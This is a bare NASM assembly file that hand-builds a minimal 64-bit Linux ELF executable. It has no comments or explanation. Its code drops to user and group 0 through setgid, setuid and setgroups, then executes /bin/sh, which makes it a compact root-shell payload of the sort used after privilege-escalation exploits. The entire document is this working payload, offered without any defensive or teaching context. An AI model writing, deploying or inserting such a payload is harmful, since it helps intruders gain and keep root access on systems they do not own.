BITS 64
ORG 0

SYS_SETGID    equ 106
SYS_SETUID    equ 105
SYS_SETGROUPS equ 116
SYS_EXECVE    equ 59

BASE        equ 0x400000
ENTRY       equ BASE + code
PAYLOAD_END equ sh_end

db 0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00
times 8 db 0
dw 2
dw 0x3e
dd 1
dq ENTRY
dq phdr
dq 0
dd 0
dw 0x40
dw 0x38
dw 1
dw 0
dw 0
dw 0

phdr:
dd 1
dd 5
dq 0
dq BASE
dq BASE
dq PAYLOAD_END
dq PAYLOAD_END
dq 0x1000

code:
    xor edi, edi
    xor esi, esi
    xor eax, eax
    mov al, SYS_SETGID
    syscall
    mov al, SYS_SETUID
    syscall
    mov al, SYS_SETGROUPS
    syscall
    push 0
    lea rax, [rel term]
    push rax
    mov rdx, rsp
    lea rdi, [rel sh]
    xor esi, esi
    push SYS_EXECVE
    pop rax
    syscall

term:
db "TERM=xterm", 0
sh:
db "/bin/sh", 0
sh_end:
times 8 db 0
